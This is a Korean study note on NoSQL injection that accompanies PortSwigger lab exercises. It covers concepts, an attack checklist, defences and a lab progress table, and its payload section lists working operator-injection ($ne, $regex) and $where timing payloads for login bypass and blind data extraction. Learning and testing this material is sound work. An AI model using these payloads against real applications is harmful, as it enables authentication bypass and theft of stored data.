# NoSQL 인젝션

- 원문 주제: NoSQL injection
- 공식 랩 목록: [LABS.md](../../LABS.md#nosql-injection)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

MongoDB 같은 NoSQL에서, 사용자 입력이 **쿼리 구조(연산자·구문)**로 해석돼 인증 우회나 데이터 유출로 이어지는 취약점.

- 구문 주입: 쿼리 문자열(예: `$where`의 JS)에 코드 삽입
- 연산자 주입: `$ne`, `$gt`, `$regex` 등 연산자를 주입해 조건을 조작

## 공격 흐름 / 체크리스트

1. 입력이 NoSQL 쿼리에 쓰이는 곳을 찾는다.
2. 특수문자(`'`, `"`, `\`, `;`, `{}`)로 에러/동작 변화를 본다(탐지).
3. JSON 입력이면 값을 연산자 객체로 바꿔 인증·필터를 우회한다.
4. `$regex`로 한 글자씩 값을 추출한다(blind).
5. `$where`/JS 평가가 가능하면 구문 주입·시간 지연을 시험한다.

## 자주 쓰는 페이로드

```text
# 연산자 주입 (JSON 로그인)
{"username":"administrator","password":{"$ne":"x"}}
{"username":{"$ne":null},"password":{"$ne":null}}

# URL 파라미터 형태
username=admin&password[$ne]=x

# regex로 값 추출 (blind)
{"username":"administrator","password":{"$regex":"^a"}}

# $where JS 주입 / 시간 지연
{"$where":"sleep(5000)"}
'||'1'=='1
```

## 방어 방법

- 입력을 **기대 타입으로 강제**한다(문자열이어야 할 자리에 객체 거부).
- 쿼리 연산자가 사용자 입력에서 오지 못하게 한다(키 화이트리스트).
- `$where`·서버 측 JS 평가를 비활성화한다.
- 드라이버의 파라미터 바인딩/스키마 검증을 쓴다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [NoSQL 인젝션 탐지하기](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-detection) |[풀이](01-nosql-injection-detection.md) |
| ⬜ | 🟢 초급 | [NoSQL 연산자 인젝션으로 인증 우회하기](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication) |[풀이](02-nosql-injection-bypass-authentication.md) |
| ⬜ | 🟡 중급 | [NoSQL 인젝션으로 데이터 빼내기](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-data) |[풀이](03-nosql-injection-extract-data.md) |
| ⬜ | 🟡 중급 | [NoSQL 연산자 인젝션으로 알 수 없는 필드 빼내기](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields) |[풀이](04-nosql-injection-extract-unknown-fields.md) |

## 참고

- [PortSwigger — NoSQL injection](https://portswigger.net/web-security/nosql-injection)
